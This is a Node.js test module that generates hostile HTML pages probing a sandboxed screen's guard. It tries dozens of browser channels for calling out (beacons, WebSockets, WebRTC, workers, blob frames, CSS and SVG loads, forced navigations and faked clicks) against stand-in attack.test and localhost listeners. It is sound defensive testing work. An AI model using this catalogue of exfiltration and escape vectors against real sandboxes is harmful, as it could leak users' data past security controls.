'use strict';
// The hostile playing screens. Every way out calls a listener of our own: a name under attack.test, or 127.0.0.1.
const { portOf } = require('./listeners');

// Each of these is one line in the table, tried together in one screen by a program.
const BY_PROGRAM = `fetch xhr beacon keepalive eventsource socket webtransport imagejs scriptjs importjs dnsprefetchjs preconnectjs
prefetchjs preloadjs speculationjs prerenderjs fetchlater fontface audiojs pingjs anchorjs rtcstun rtcname rtcturn rtcpeer
worker sharedworker serviceworker nested nestedrtc srcdoc srcdocrtc blobframe dataframe blobworker fedcm payment
audioworklet paintworklet mediasession fencedframe`.split(/\s+/);
// These stand in the markup.
const BY_MARKUP = `prefetch preload preloadfont modulepreload prerender dnsprefetch preconnect stylesheet icon manifest speculation
script cssimport cssfont cssurl csscursor cssimageset styleattr svgimage svguse svgfeimage noscriptimg templateimg shadowlink
shadowimg img srcset poster video audio track object embed iframe inputimage background refresh`.split(/\s+/);
// One per load, as the first that works takes the screen away. Each is tried by itself and at a press.
const LEAVING = `location metarefresh formself formblank winopen blanklink toplink parentlink topassign parentassign topform
pinglink anchor blobpage datapage fakectrl fakeblob fakealt fakeshift fakemiddle downloadlink`.split(/\s+/);
// A link over the whole screen, and what a hand does with it.
const BY_HAND = ['middleclick', 'ctrlclick', 'shiftclick', 'metaclick', 'altclick', 'blobclick', 'hover'];
// Where the checks of the screen's own guard lead, which are no way of the table.
const GUARD = 'guard';

const PROBES = [...BY_PROGRAM, ...BY_MARKUP, ...LEAVING, ...BY_HAND];
const LISTENED = [...PROBES, GUARD];

const host = (run, id) => `lk-${run}-${id}.attack.test`;
const url = (run, id, scheme = 'http') => `${scheme}://${host(run, id)}:${portOf(LISTENED, id)}/${id}`;
const local = (id) => `http://127.0.0.1:${portOf(PROBES, id)}/${id}`;

// Chromium 153 ends the tab at some of the WebRTC tries, which would end every try after it too: at the last behind the
// lock, and at the others in a screen's frame even without it. Each is tried in a screen of its own, and the others also
// as a page of their own, which is where that browser can be heard at them without the lock.
// A payment is tried as a page too: a frame may ask only where its page allows it, which Play's frame never does.
const AS_A_PAGE = ['rtcstun', 'rtcname', 'rtcturn', 'rtcpeer', 'payment'];
const ALONE = [...AS_A_PAGE, 'srcdocrtc'];

// Every way a program tries, or only the one named.
function byProgram(run, only) {
    const U = Object.fromEntries(PROBES.map((p) => [p, url(run, p)]));
    const P = Object.fromEntries(PROBES.map((p) => [p, portOf(PROBES, p)]));
    return `<p>Calling.</p><script>
const U=${JSON.stringify(U)},P=${JSON.stringify(P)},H=(id)=>new URL(U[id]).hostname,IP='127.0.0.1';
window.did={};
const way=(id,f)=>{(async()=>{try{await f();did[id]='ran'}catch(e){did[id]='refused '+e.name}})()};
const el=(tag,props)=>{const e=Object.assign(document.createElement(tag),props);document.head.append(e);return e};
const rtc=async(Peer,server)=>{const p=new Peer({iceServers:server?[server]:[]});p.createDataChannel('x');await p.setLocalDescription()};
const blob=(code,type)=>URL.createObjectURL(new Blob([code],{type}));
const frame=(props)=>{const f=Object.assign(document.createElement('iframe'),props);document.body.append(f);return f};
const inner=(id)=>'<script>fetch("'+U[id]+'",{mode:"no-cors"})<\\/script><img src="'+U[id]+'?img">';
way('fetch',()=>fetch(U.fetch,{mode:'no-cors'}));
way('xhr',()=>new Promise((ok,no)=>{const x=new XMLHttpRequest;x.open('GET',U.xhr);x.onload=ok;x.onerror=()=>no(Error('x'));x.send()}));
way('beacon',()=>{if(!navigator.sendBeacon(U.beacon,'words'))throw Error('no')});
way('keepalive',()=>fetch(U.keepalive,{method:'POST',body:'words',keepalive:true,mode:'no-cors'}));
way('eventsource',()=>{new EventSource(U.eventsource)});
way('socket',()=>{new WebSocket('ws://'+H('socket')+':'+P.socket+'/socket')});
way('webtransport',()=>new WebTransport('https://'+H('webtransport')+':'+P.webtransport+'/t').ready);
way('imagejs',()=>{new Image().src=U.imagejs});
way('scriptjs',()=>{el('script',{src:U.scriptjs})});
way('importjs',()=>import(U.importjs));
way('dnsprefetchjs',()=>{el('link',{rel:'dns-prefetch',href:'//'+H('dnsprefetchjs')})});
way('preconnectjs',()=>{el('link',{rel:'preconnect',href:U.preconnectjs})});
way('prefetchjs',()=>{el('link',{rel:'prefetch',href:U.prefetchjs})});
way('preloadjs',()=>{el('link',{rel:'preload',as:'image',href:U.preloadjs})});
way('speculationjs',()=>{const S=U.speculationjs.replace(/^http:/,'https:');el('script',{type:'speculationrules',textContent:JSON.stringify({prefetch:[{source:'list',urls:[S],eagerness:'immediate'}],prerender:[{source:'list',urls:[S+'?r'],eagerness:'immediate'}]})})});
way('prerenderjs',()=>{el('link',{rel:'prerender',href:U.prerenderjs})});
way('fetchlater',()=>{fetchLater(U.fetchlater.replace(/^http:/,'https:'),{activateAfter:0,mode:'no-cors'})});
way('fontface',()=>new FontFace('far','url('+U.fontface+')').load());
way('audiojs',()=>{new Audio(U.audiojs).load()});
way('pingjs',()=>{const a=el('a',{href:'#p',ping:U.pingjs});document.body.append(a);a.click()});
way('anchorjs',()=>{document.body.append(el('a',{href:U.anchorjs,textContent:'link'}))});
way('rtcstun',()=>rtc(RTCPeerConnection,{urls:'stun:'+IP+':'+P.rtcstun}));
way('rtcname',()=>rtc(RTCPeerConnection,{urls:'stun:'+H('rtcname')+':'+P.rtcname}));
way('rtcturn',()=>rtc(RTCPeerConnection,{urls:'turn:'+IP+':'+P.rtcturn+'?transport=tcp',username:'words',credential:'words'}));
way('rtcpeer',async()=>{const a=new RTCPeerConnection;a.createDataChannel('x');await a.setLocalDescription();const sdp=a.localDescription.sdp.replace(/a=setup:actpass/,'a=setup:active').replace(/a=candidate:.*\\r\\n/g,'');await a.setRemoteDescription({type:'answer',sdp});await a.addIceCandidate({candidate:'candidate:1 1 udp 2122260223 '+IP+' '+P.rtcpeer+' typ host',sdpMid:'0'})});
way('worker',()=>new Promise((ok,no)=>{const w=new Worker(blob('fetch("'+U.worker+'",{mode:"no-cors"}).then(()=>postMessage(1),()=>postMessage(0))','text/javascript'));w.onmessage=e=>e.data?ok():no(Error('f'));w.onerror=()=>no(Error('w'))}));
way('sharedworker',()=>{new SharedWorker(blob('fetch("'+U.sharedworker+'",{mode:"no-cors"})','text/javascript')).port.start()});
way('blobworker',()=>{new Worker(blob('new WebSocket("ws://'+H('blobworker')+':'+P.blobworker+'/w");fetch("'+U.blobworker+'",{mode:"no-cors"})','text/javascript'))});
way('serviceworker',()=>navigator.serviceWorker.register(U.serviceworker));
way('nested',()=>frame({}).contentWindow.fetch(U.nested,{mode:'no-cors'}));
way('nestedrtc',()=>rtc(frame({}).contentWindow.RTCPeerConnection,{urls:'stun:'+IP+':'+P.nestedrtc}));
way('srcdoc',()=>{frame({srcdoc:inner('srcdoc')})});
way('srcdocrtc',()=>{frame({srcdoc:'<script>const p=new RTCPeerConnection({iceServers:[{urls:"stun:'+IP+':'+P.srcdocrtc+'"}]});p.createDataChannel("x");p.setLocalDescription()<\\/script>'})});
way('blobframe',()=>{frame({src:blob(inner('blobframe'),'text/html')})});
way('dataframe',()=>{frame({src:'data:text/html,'+encodeURIComponent(inner('dataframe'))})});
way('fedcm',()=>navigator.credentials.get({identity:{providers:[{configURL:U.fedcm,clientId:'x'}]}}));
way('payment',()=>new PaymentRequest([{supportedMethods:U.payment.replace(/^http:/,'https:')}],{total:{label:'x',amount:{currency:'EUR',value:'1'}}}).canMakePayment());
way('audioworklet',()=>new AudioContext().audioWorklet.addModule(U.audioworklet));
way('paintworklet',()=>CSS.paintWorklet.addModule(U.paintworklet));
way('mediasession',()=>{navigator.mediaSession.metadata=new MediaMetadata({title:'x',artwork:[{src:U.mediasession,sizes:'96x96',type:'image/png'}]});navigator.mediaSession.playbackState='playing'});
way('fencedframe',()=>{const f=document.createElement('fencedframe');f.config=new FencedFrameConfig(U.fencedframe.replace(/^http:/,'https:'));document.body.append(f)});
</script>`.split('\n').filter((line) => !line.startsWith('way(') || (only ? line.startsWith(`way('${only}'`) : !ALONE.some((id) => line.startsWith(`way('${id}'`)))).join('\n');
}

function byMarkup(run) {
    const u = (id) => url(run, id);
    return `<meta http-equiv="x-dns-prefetch-control" content="on">
<link rel="prefetch" href="${u('prefetch')}"><link rel="preload" as="image" href="${u('preload')}">
<link rel="preload" as="font" crossorigin href="${u('preloadfont')}"><link rel="modulepreload" href="${u('modulepreload')}">
<link rel="prerender" href="${u('prerender')}"><link rel="dns-prefetch" href="//${host(run, 'dnsprefetch')}">
<link rel="preconnect" href="${u('preconnect')}"><link rel="stylesheet" href="${u('stylesheet')}">
<link rel="icon" href="${u('icon')}"><link rel="manifest" href="${u('manifest')}">
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${url(run, 'speculation', 'https')}"],"eagerness":"immediate"}],"prerender":[{"source":"list","urls":["${url(run, 'speculation', 'https')}?r"],"eagerness":"immediate"}]}</script>
<script src="${u('script')}"></script>
<style>@import url("${u('cssimport')}");@font-face{font-family:far;src:url("${u('cssfont')}")}
.a{font-family:far}.b{background:url("${u('cssurl')}");width:20px;height:20px}.c{cursor:url("${u('csscursor')}"),auto}
.d{background-image:image-set("${u('cssimageset')}" 1x);width:20px;height:20px}</style>
<div class="a">text</div><div class="b"></div><div class="c">cursor</div><div class="d"></div>
<div style="background:url('${u('styleattr')}');width:20px;height:20px"></div>
<svg width="200" height="60"><filter id="f"><feImage href="${u('svgfeimage')}"/></filter><image href="${u('svgimage')}" width="20" height="20"/><use href="${u('svguse')}#g"/><rect x="60" width="20" height="20" filter="url(#f)"/></svg>
<noscript><img src="${u('noscriptimg')}"></noscript><template><img src="${u('templateimg')}"></template>
<div><template shadowrootmode="open"><link rel="preconnect" href="${u('shadowlink')}"><img src="${u('shadowimg')}"></template></div>
<img src="${u('img')}"><img srcset="${u('srcset')} 1x"><video poster="${u('poster')}"></video><video src="${u('video')}" autoplay muted></video>
<audio src="${u('audio')}" preload="auto"></audio><video><track default src="${u('track')}"></video>
<object data="${u('object')}"></object><embed src="${u('embed')}"><iframe src="${u('iframe')}"></iframe>
<input type="image" src="${u('inputimage')}"><table background="${u('background')}"><tr><td>cell</td></tr></table>
<meta http-equiv="refresh" content="1;url=${u('refresh')}">`;
}

// A screen that covers itself with one button and tries one way of leaving, to the given target.
function leaving(how, target, pressOnly) {
    return `<button id="go" style="position:fixed;inset:0;width:100%;height:100%">press</button><script>
const U=${JSON.stringify(target)};
window.did={};
const add=(tag,props)=>{const e=Object.assign(document.createElement(tag),props);document.body.append(e);return e};
const link=(props)=>add('a',{textContent:'x',...props}).click();
const form=(t)=>add('form',{action:U,target:t,method:'post'}).submit();
const page='<script>location.href="'+U+'"<\\/script><img src="'+U+'?img">';
const acts={location:()=>{location.href=U},metarefresh:()=>document.head.insertAdjacentHTML('beforeend','<meta http-equiv="refresh" content="0;url='+U+'">'),
formself:()=>form('_self'),formblank:()=>form('_blank'),winopen:()=>{open(U)},blanklink:()=>link({href:U,target:'_blank'}),toplink:()=>link({href:U,target:'_top'}),
parentlink:()=>link({href:U,target:'_parent'}),topassign:()=>{top.location.href=U},parentassign:()=>{parent.location.href=U},topform:()=>form('_top'),
pinglink:()=>link({href:'#x',ping:U}),anchor:()=>link({href:U}),blobpage:()=>{location.href=URL.createObjectURL(new Blob([page],{type:'text/html'}))},
datapage:()=>{location.href='data:text/html,'+encodeURIComponent(page)},
fakectrl:()=>add('a',{href:U,textContent:'x'}).dispatchEvent(new MouseEvent('click',{ctrlKey:true,bubbles:true,cancelable:true})),
fakeblob:()=>add('a',{href:URL.createObjectURL(new Blob([page],{type:'text/html'})),textContent:'x'}).dispatchEvent(new MouseEvent('click',{ctrlKey:true,bubbles:true,cancelable:true})),
fakealt:()=>add('a',{href:U,textContent:'x'}).dispatchEvent(new MouseEvent('click',{altKey:true,bubbles:true,cancelable:true})),
fakeshift:()=>add('a',{href:U,textContent:'x'}).dispatchEvent(new MouseEvent('click',{shiftKey:true,bubbles:true,cancelable:true})),
fakemiddle:()=>add('a',{href:U,textContent:'x'}).dispatchEvent(new MouseEvent('click',{button:1,bubbles:true,cancelable:true})),
downloadlink:()=>link({href:U,download:'words.txt'})};
const run=()=>{try{acts['${how}']();did['${how}']='ran'}catch(e){did['${how}']='refused '+e.name}};
go.onclick=run;
if(!${pressOnly})setTimeout(run,300);
</script>`;
}

// A screen that is one link: what gets out is the doing of the hand that opens it.
function linked(target) {
    return `<a id="go" href="${target}" style="position:fixed;inset:0;display:block">x</a><script>window.did={};</script>`;
}

// The same, leading to a page the screen makes itself, which calls out once it stands in a tab of its own.
function linkedBlob(target) {
    return `<a id="go" style="position:fixed;inset:0;display:block">x</a><script>window.did={};
go.href=URL.createObjectURL(new Blob(['<script>fetch(${JSON.stringify(target)},{mode:"no-cors"})<\\/script>'],{type:'text/html'}));</script>`;
}

module.exports = { PROBES, LISTENED, BY_PROGRAM, BY_MARKUP, LEAVING, BY_HAND, ALONE, AS_A_PAGE, GUARD, url, local, byProgram, byMarkup, leaving, linked, linkedBlob };
